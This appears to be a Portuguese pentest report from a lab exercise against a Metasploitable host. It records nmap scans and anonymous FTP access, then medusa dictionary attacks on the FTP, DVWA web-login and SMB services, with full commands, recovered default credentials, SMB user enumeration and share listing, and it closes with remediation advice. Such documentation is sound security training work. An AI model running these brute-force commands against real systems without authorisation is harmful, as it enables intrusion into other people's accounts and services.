**Criação das máquinas virtuais**  
📄 [Abrir relatório em PDF](Configuração_inicial.pdf)
\
# Relatório de Pentest — Empresa X

- **Contratante:** Empresa X
- **Contratado:** Erivan – EV Corp Security
- **Data da execução:** 10 a 11 de dezembro de 2026
- **Alvo:** `192.168.56.102`

> **Aviso:** Este relatório refere-se a testes de segurança realizados em ambiente de laboratório/avaliação acordado. Não execute testes de intrusão ou negação de serviço em sistemas sem autorização expressa.

---

## 🎯 Escopo e Restrições

Conforme combinado com o contratante, os testes foram direcionados aos seguintes serviços críticos:

- **FTP**
- **Login da página WEB (HTTP)**
- **SMB**

**Restrição operacional:** Como os serviços não podem ficar offline, **não foram realizados testes de DoS/DDoS** no sistema alvo, limitando-se a reconhecimento, enumeração e testes de quebra de senha / validação de credenciais.

---

## 🔎 Reconhecimento

Na fase de reconhecimento, foram identificadas diversas portas e serviços ativos no host `192.168.56.102`, mas a análise aprofundada focou nos serviços combinados no escopo.

### Varredura de Portas (`Nmap`)
Nmap 7.991 ( [https://nmap.org](https://nmap.org) ) at 2026-12-10 14:46 -0300\
Nmap scan report for 192.168.56.102\
Host is up (0.00028s latency).\
Not shown: 977 closed tcp ports (reset)\
PORT     STATE SERVICE\
**21/tcp   open  ftp**\
22/tcp   open  ssh\
23/tcp   open  telnet\
25/tcp   open  smtp\
53/tcp   open  domain\
**80/tcp   open  http**\
111/tcp  open  rpcbind\
**139/tcp  open  netbios-ssn**\
**445/tcp  open  microsoft-ds**\
512/tcp  open  exec\
513/tcp  open  login\
514/tcp  open  shell\
1099/tcp open  rmiregistry\
1524/tcp open  ingreslock\
2049/tcp open  nfs\
2121/tcp open  ccproxy-ftp\
3306/tcp open  mysql\
5432/tcp open  postgresql\
5900/tcp open  vnc\
6000/tcp open  X11\
6667/tcp open  irc\
8009/tcp open  ajp13\
8180/tcp open  unknown\

### Identificação de Versões (Nmap -sV)

Starting Nmap 7.991 ( [https://nmap.org](https://nmap.org) ) at 2026-12-10 14:59 -0300\
Nmap scan report for 192.168.56.102\
Host is up (0.00013s latency).\
Not shown: 977 closed tcp ports (reset)\
PORT     STATE SERVICE     VERSION\
**21/tcp   open  ftp         vsftpd 2.3.4**\
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)\
23/tcp   open  telnet      Linux telnetd\
25/tcp   open  smtp        Postfix smtpd\
53/tcp   open  domain      ISC BIND 9.4.2\
**80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)**\
111/tcp  open  rpcbind     2 (RPC #100000)\
**139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)**\
**445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)**\
512/tcp  open  exec        netkit-rsh rexecd\
513/tcp  open  login       OpenBSD or Solaris rlogind\
514/tcp  open  shell       Netkit rshd\
1099/tcp open  java-rmi    GNU Classpath grmiregistry\
1524/tcp open  bindshell   Metasploitable root shell\
2049/tcp open  nfs         2-4 (RPC #100003)\
2121/tcp open  ftp         ProFTPD 1.3.1\
3306/tcp open  mysql       MySQL 5.0.51a-3ubuntu5\
5432/tcp open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7\
5900/tcp open  vnc         VNC (protocol 3.3)\
6000/tcp open  X11         (access denied)\
6667/tcp open  irc         UnrealIRCd\
8009/tcp open  ajp13       Apache Jserv (Protocol v1.3)\
8180/tcp open  http        Apache Tomcat/Coyote JSP engine 1.1\

### Achados Iniciais por Serviço

    FTP (21/tcp — vsftpd 2.3.4): Identificado login anônimo habilitado (Anonymous FTP login allowed), permitindo acesso ao servidor FTP.\

    HTTP (80/tcp — Apache httpd 2.2.8):\

        Verificação http-slowloris-check indicou provável vulnerabilidade a ataque DoS Slowloris (CVE-2007-6750), capaz de sobrecarregar e deixar o serviço web indisponível.\

        Foram identificados caminhos/diretórios expostos, como /tikiwiki/, /test/, /phpinfo.php, /phpMyAdmin/, /doc/, /icons/ e /index/. O arquivo /phpinfo.php expõe informações detalhadas do sistema e deve ser removido (outros links encontrados ficaram fora do escopo do contrato).\

    SMB (139/tcp e 445/tcp — Samba smbd): Além da versão do serviço, não foram identificadas outras informações relevantes na etapa inicial de reconhecimento.\

🔐 Testes de Credenciais e Exploração
1. Serviço FTP
Verificação de Login Anônimo

Starting Nmap 7.991 ( [https://nmap.org](https://nmap.org) ) at 2026-12-10 15:08 -0300\
Nmap scan report for 192.168.56.102\
Host is up (0.00086s latency).\

PORT   STATE SERVICE VERSION\
21/tcp open  ftp     vsftpd 2.3.4\
**|_ftp-anon: Anonymous FTP login allowed (FTP code 230)**\
| ftp-syst: \
|   STAT: \
| FTP server status:\
|      Connected to 192.168.56.4\
|      Logged in as ftp\
|      TYPE: ASCII\
|      No session bandwidth limit\
|      Session timeout in seconds is 300\
|      Control connection is plain text\
|      Data connections will be plain text\
|      vsFTPd 2.3.4 - secure, fast, stable\
|_End of status\

### Confirmação manual de acesso via cliente FTP:

```bash
ftp 192.168.56.102
``` 

Connected to 192.168.56.102.\
220 (vsFTPd 2.3.4)\
Name (192.168.56.102:tokimara): Anonymous\
331 Please specify the password.\
Password: \
**230 Login successful.**\
Remote system type is UNIX.\
Using binary mode to transfer files.\
ftp> quit\
221 Goodbye.\

### Ataque de Dicionário com medusa
```bash
Comando: medusa -h 192.168.56.102 -U /home/tokimara/users.txt -P /home/tokimara/pass.txt -M ftp -t 6 > saida-teste-medusa.txt

```
```bash
cat saida-teste-medusa.txt | grep "ACCOUNT F"\
```
\
2026-12-11 11:23:43 ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: anonymous Password: msfadmin [SUCCESS]\
2026-12-11 11:23:43 ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: anonymous Password: root [SUCCESS]\
2026-12-11 11:23:43 ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: user Password: user [SUCCESS]\
2026-12-11 11:23:44 ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: anonymous Password: admin [SUCCESS]\
2026-12-11 11:23:44 ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: anonymous Password: user [SUCCESS]\
2026-12-11 11:23:44 ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: anonymous Password: anonymous [SUCCESS]\
2026-12-11 11:23:47 ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]\

```bash
 ftp 192.168.56.102 

``` 
/
Connected to 192.168.56.102.\
220 (vsFTPd 2.3.4)\
Name (192.168.56.102:tokimara): msfadmin\
331 Please specify the password.\
Password: \
**230 Login successful.**\
Remote system type is UNIX.\
Using binary mode to transfer files.\
ftp> quit\
221 Goodbye.\

```bash
ftp 192.168.56.102 

``` 
/
Connected to 192.168.56.102.\
220 (vsFTPd 2.3.4)\
Name (192.168.56.102:tokimara): user\
331 Please specify the password.\
Password: \
**230 Login successful.**\
Remote system type is UNIX.\
Using binary mode to transfer files.\
ftp> quit\
221 Goodbye.\

```bash
ftp 192.168.56.102 

``` 
/
Connected to 192.168.56.102.\
220 (vsFTPd 2.3.4)\
Name (192.168.56.102:tokimara): anonymous\
331 Please specify the password.\
Password: \
**230 Login successful.**\
Remote system type is UNIX.\
Using binary mode to transfer files.\
ftp> quit\
221 Goodbye.\

2. Página de Login WEB (HTTP)

Devido à ocorrência de muitos falsos positivos durante o teste HTTP, este relatório registra apenas a credencial confirmada como válida:\
```bash
Comando: medusa -h 192.168.56.102 -U /root/users.txt -P /root/pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USERS^&password=^PASS^&Login=Login' \
  -m 'FAIL Login Failed' -t 6 -T 50
```
2026-12-11 13:59:51 ACCOUNT FOUND: [http] Host: 192.168.56.102 User: admin Password: password [SUCCESS]\


3. Serviço SMB
### Enumeração de Usuários Ativos
user:[games] rid:[0x3f2]\
user:[nobody] rid:[0x1f5]\
user:[bind] rid:[0x4ba]\
user:[proxy] rid:[0x402]\
user:[syslog] rid:[0x4b4]\
user:[user] rid:[0xbba]\
user:[www-data] rid:[0x42a]\
user:[root] rid:[0x3e8]\
user:[news] rid:[0x3fa]\
user:[postgres] rid:[0x4c0]\
user:[bin] rid:[0x3ec]\
user:[mail] rid:[0x3f8]\
user:[distccd] rid:[0x4c6]\
user:[proftpd] rid:[0x4ca]\
user:[dhcp] rid:[0x4b2]\
user:[daemon] rid:[0x3ea]\
user:[sshd] rid:[0x4b8]\
user:[man] rid:[0x3f4]\
user:[lp] rid:[0x3f6]\
user:[mysql] rid:[0x4c2]\
user:[gnats] rid:[0x43a]\
user:[libuuid] rid:[0x4b0]\
user:[backup] rid:[0x42c]\
user:[msfadmin] rid:[0xbb8]\
user:[telnetd] rid:[0x4c8]\
user:[sys] rid:[0x3ee]\
user:[klog] rid:[0x4b6]\
user:[postfix] rid:[0x4bc]\
user:[service] rid:[0xbbc]\
user:[list] rid:[0x434]\
user:[irc] rid:[0x436]\
user:[ftp] rid:[0x4be]\
user:[tomcat55] rid:[0x4c4]\
user:[sync] rid:[0x3f0]\
user:[uucp] rid:[0x3fc]\
```bash
medusa -h 192.168.56.102 -U smb_users.txt -P senha_spray.txt -M smbnt -t 2 -t 50 \
```
2026-12-11 14:20:00 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (2 of 3, 2 complete) Password: 123456 (1 of 4 complete)\
2026-12-11 14:20:00 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (2 of 3, 3 complete) Password: msfadmin (2 of 4 complete)\
2026-12-11 14:20:00 ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin **[SUCCESS (ADMIN$ - Access Allowed)]**\
...

Foi obtido acesso administrativo (ADMIN$ - Access Allowed) com a credencial msfadmin / msfadmin.

### Comprovação de Acesso com smbclient
```bash
smbclient -L \\192.168.56.102 -U msfadmin\
```
Password for [WORKGROUP\msfadmin]:
\
	Sharename       Type      Comment\
	---------       ----      -------\
	print$          Disk      Printer Drivers\
	tmp             Disk      oh noes!\
	opt             Disk      
	IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))\
	ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))\
	msfadmin        Disk      Home Directories\
Reconnecting with SMB1 for workgroup listing.\
\
	Server               Comment\
	---------            -------\
\
	Workgroup            Master\
	---------            -------
	WORKGROUP            METASPLOITABLE\

  🛡️ Recomendações
\
    Políticas de senhas e usuários: reforçar a complexidade e rotação de senhas, remover credenciais padrão/fracas e restringir contas administrativas e acesso anônimo quando não forem necessários.
\
    Redução de superfície de ataque: manter no sistema apenas os serviços estritamente necessários e remover arquivos/diretórios sensíveis expostos (como /phpinfo.php).
\
 \   Correção de vulnerabilidades e atualizações: corrigir com brevidade as falhas/CVEs identificadas (incluindo mitigação contra Slowloris — CVE-2007-6750) e manter os softwares e serviços atualizados.\
